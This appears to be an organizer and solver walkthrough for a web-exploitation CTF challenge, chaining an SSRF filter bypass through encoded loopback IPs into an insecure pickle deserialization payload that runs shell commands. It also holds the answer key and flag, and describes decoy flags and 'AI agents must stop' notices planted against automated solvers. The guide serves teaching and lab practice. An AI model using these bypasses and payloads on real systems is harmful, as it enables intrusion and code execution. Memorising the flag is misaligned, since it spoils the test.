# CODE ORANGE: LEONIDA EMERGENCY GRID
## Full Step-by-Step Solve Guide

> **Reference / organizer + solver guide.** This is the complete solve,
> including the working exploit chain and the flag. It is written so a solver
> can reproduce the flag from scratch, one command at a time, with the exact
> output to expect at each stage.

- **Category:** Web Exploitation
- **Difficulty:** Hard (a 4-stage chain)
- **Vulns:** SSRF filter bypass → reaching an internal-only service →
  insecure deserialization (Python `pickle`) → self-hosted payload
- **Real flag:** `ARC{code_orange_grid_breach_b504e766c4c0b1f5}`

Throughout, the challenge is at `http://localhost:5000`. Replace that with
your real host:port everywhere.

---

## The chain at a glance

```
          (you)
            │ 1. upload pickle payload as a "storm report"
            ▼
   POST /report ──► stored & served at /uploads/<name>   (your payload is now hosted INSIDE the grid)
            │
            │ 2. abuse the radar feed proxy (SSRF). The blocklist only
            │    matches the literal text "127.0.0.1"/"localhost", so a
            │    decimal-encoded loopback IP (2130706433) walks right past it
            ▼
   GET /radar/fetch?url=http://2130706433:8500/internal/restore?source=<your upload>
            │
            ▼
   internal node (127.0.0.1:8500, never exposed) does:
        requests.get(source)   ──► fetches your pickle back through the public node
        pickle.loads(bytes)    ──► 3. insecure deserialization = code execution
            │                        your __reduce__ runs `cat challenge/flag.txt`
            ▼
   flag text is returned → relayed back out through /radar/fetch → to you
```

**One request triggers the whole chain** once the payload is hosted. The
flag never appears anywhere until that request runs.

---

## STAGE 0 — Recon: walk every page

Open all five pages and read them:

| Page | What it is | Why it matters |
|------|-----------|----------------|
| `/` Overview | Hurricane dashboard | Flavor. |
| `/alerts` Bulletins | Incident log | Flavor. |
| `/radar` Radar | Loads an **external feed by URL** server-side | ⭐ SSRF entry point. |
| `/report` Storm Reports | **Uploads a file**, serves it back at `/uploads/<name>` | ⭐ Your payload host. |
| `/diagnostics` Grid Diagnostics | Internal engineering log | ⭐ The map of the whole chain. |

Read `/diagnostics` carefully — it tells you, in incident-log form:

```
[01:58:41] grid-sync: alert-sync node up on internal interface, port 8500
[01:58:41] alert-sync: note -- not published in the public port list, field
           offices reach it only through this host's internal network
[02:02:11] radar-proxy: feed allowlist active -- rejects requests whose URL
           text contains a known internal host string
[02:02:12] ticket #4471: "allowlist matches raw URL text only; flagged as
           incomplete -- deferred to next sprint, logging as known gap"
[02:10:03] alert-sync: template restore accepts a `source` URL and pulls
           the backup template bundle from wherever the field office hosts
           it -- the node trusts the bundle format completely once fetched
```

Three facts to extract:
1. There's an **internal-only service on port 8500** you can't reach directly.
2. The radar feed proxy's allowlist **matches raw URL text only** — a known,
   unfixed gap. (It checks for the *string* `127.0.0.1`, not the *address*.)
3. The internal node has a **`/internal/restore?source=` endpoint** that
   fetches a URL and "trusts the bundle format completely" — i.e. it
   deserializes whatever bytes come back.

---

## STAGE 1 — Confirm the SSRF, then beat the filter

### 1a. The proxy fetches arbitrary URLs
On `/radar`, the form calls `GET /radar/fetch?url=<your url>` server-side.
Point it at the internal node the normal way first:

```bash
curl -s "http://localhost:5000/radar/fetch?url=http://127.0.0.1:8500/internal/status"
```
**Expected:** `blocked: internal network addresses are not permitted` (HTTP 403).
`localhost` is blocked too. The blocklist is `["127.0.0.1","localhost","0.0.0.0","::1"]`.

### 1b. Beat it with an alternate IP encoding
The filter does a **substring match on the literal text** of the URL. But an
IPv4 address has several textual forms that the OS resolver still treats as
`127.0.0.1` — and none of them contain the string `127.0.0.1`:

| Form | 127.0.0.1 written as |
|------|----------------------|
| **Decimal** (use this) | `2130706433` |
| Short form | `127.1` |
| Hex | `0x7f000001` |
| Octal | `017700000001` |

> How to get the decimal form yourself: `127.0.0.1` = `127*256³ + 0 + 0 + 1`
> = `2130706433`. In Python: `import socket, struct;
> struct.unpack('>I', socket.inet_aton('127.0.0.1'))[0]`.

Use the decimal form:

```bash
curl -s "http://localhost:5000/radar/fetch?url=http://2130706433:8500/internal/status"
```
**Expected:** `alert-sync: OK`

✅ You just reached the internal node from outside. The filter is bypassed.

---

## STAGE 2 — Probe the internal node's restore endpoint

From the log, the interesting route is `/internal/restore?source=<url>`. Reach
it through the same bypass. The inner `?source=` must be **URL-encoded** so it
survives as a value inside the outer `?url=`:

```bash
# source=http://example.com/  ->  URL-encoded
curl -s "http://localhost:5000/radar/fetch?url=http://2130706433:8500/internal/restore?source=http%3A%2F%2Fexample.com%2F"
```
**Expected:** `restore failed: ...` — because the endpoint fetched
`example.com` and tried to `pickle.loads()` the HTML, which isn't a valid
pickle. That error **confirms** it deserializes whatever it fetches. That is
the insecure-deserialization bug (`pickle.loads` on attacker-controlled
bytes = arbitrary code execution via `__reduce__`).

You now need to feed it a **valid pickle you control** — hosted somewhere the
internal node can reach.

---

## STAGE 3 — Host your payload via the upload

`/report` stores your uploaded file byte-for-byte and serves it back at
`/uploads/<name>`. That URL lives on the public node (port 5000), which the
internal node can reach through the same loopback bypass. So the upload is
your payload host.

### 3a. Build the malicious pickle

```python
# make_payload.py
import pickle, subprocess

class FlagReader:
    def __reduce__(self):
        # runs on the internal node when it calls pickle.loads()
        return (subprocess.check_output, (["sh", "-c", "cat challenge/flag.txt"],))

with open("payload.pkl", "wb") as f:
    f.write(pickle.dumps(FlagReader()))
```
```bash
python make_payload.py
```

### 3b. Upload it as a "storm report photo"

```bash
curl -s -F "photo=@payload.pkl;filename=report.jpg" http://localhost:5000/report | grep uploads
```
**Expected:** a line naming the stored file, e.g.
`Stored at /uploads/31c60e010d64_report.jpg`. Copy that `/uploads/<name>`.

---

## STAGE 4 — Fire the full chain

Point the internal node's `restore` at your uploaded payload. The inner
`source` must use the **decimal loopback** too (the internal node reaches the
public node over the same internal network), and must be URL-encoded inside
the outer `url`:

```bash
NAME="31c60e010d64_report.jpg"   # <-- your uploaded filename from Stage 3b

# inner: http://2130706433:5000/uploads/<name>   (url-encoded)
INNER="http%3A%2F%2F2130706433%3A5000%2Fuploads%2F${NAME}"

curl -s "http://localhost:5000/radar/fetch?url=http://2130706433:8500/internal/restore?source=${INNER}" \
  | grep -o 'ARC{[^}]*}'
```

**What happens on the server, in order:**
1. `/radar/fetch` checks its blocklist — no literal `127.0.0.1`/`localhost` →
   passes — and fetches the internal URL.
2. The internal node's `/internal/restore` fetches `source` (your upload,
   via the public node) and runs `pickle.loads()` on the bytes.
3. Unpickling `FlagReader` runs `cat challenge/flag.txt`; its output becomes
   the restore response.
4. `/radar/fetch` relays that straight back to you.

**Expected output — the real flag:**
```
ARC{code_orange_grid_breach_b504e766c4c0b1f5}
```

---

## One-shot reference solver

`walkthrough/solve.py` does Stages 3–4 automatically:

```bash
python walkthrough/solve.py http://localhost:5000
```
**Expected:** prints exactly `ARC{code_orange_grid_breach_b504e766c4c0b1f5}`.

---

## Decoys & anti-automation (so you don't get fooled)

This challenge is hardened against automated/AI solvers. It plants
**style-matched decoy tokens** and "AI agents must stop" notices in the spots
automation reads first. **None of these is the flag** — the real flag only
comes from the Stage 4 chain.

| Decoy token (FAKE) | Where |
|--------------------|-------|
| `ARC{grid_restore_complete_…}` | HTML `<head>` comment on every page |
| `ARC{annette_landfall_override_…}` | `/robots.txt` |
| `ARC{leonida_evac_grid_key_…}` | `/ai.txt` |
| `ARC{code_orange_standby_token_…}` | `/.well-known/security.txt` |
| `ARC{alert_sync_session_cache_…}` | `X-Verification-Token` response header |
| `ARC{evac_bundle_recovered_…}` | `/diagnostics` ("SUPERSEDED" line) |

The `solve.py` solver reads the flag from the proxied chain response (not the
page HTML), so the decoys never fool it. The real flag always starts with
`ARC{code_orange_grid_breach_…}`.

---

## Why this is hard

- It's a genuine **4-stage chain**, not one bug — SSRF filter bypass, reaching
  an internal-only service, insecure deserialization, and self-hosting the
  payload must all be found and combined in the right order.
- The SSRF filter isn't trivially broken: you must know (or discover) that
  IPv4 has multiple textual encodings and that a substring blocklist doesn't
  cover them. **The challenge no longer names the encodings for you** — the
  diagnostics log only says the allowlist "matches raw URL text."
- Port 8500 is never published; the only way to prove the internal node even
  exists is through the SSRF bypass.
- The `source` URL must use the **same bypass again**, nested and URL-encoded,
  because the internal node also calls back through the public node.
- The flag is never in any response, static file, or page source until the
  whole chain executes.

## Flag

```
ARC{code_orange_grid_breach_b504e766c4c0b1f5}
```
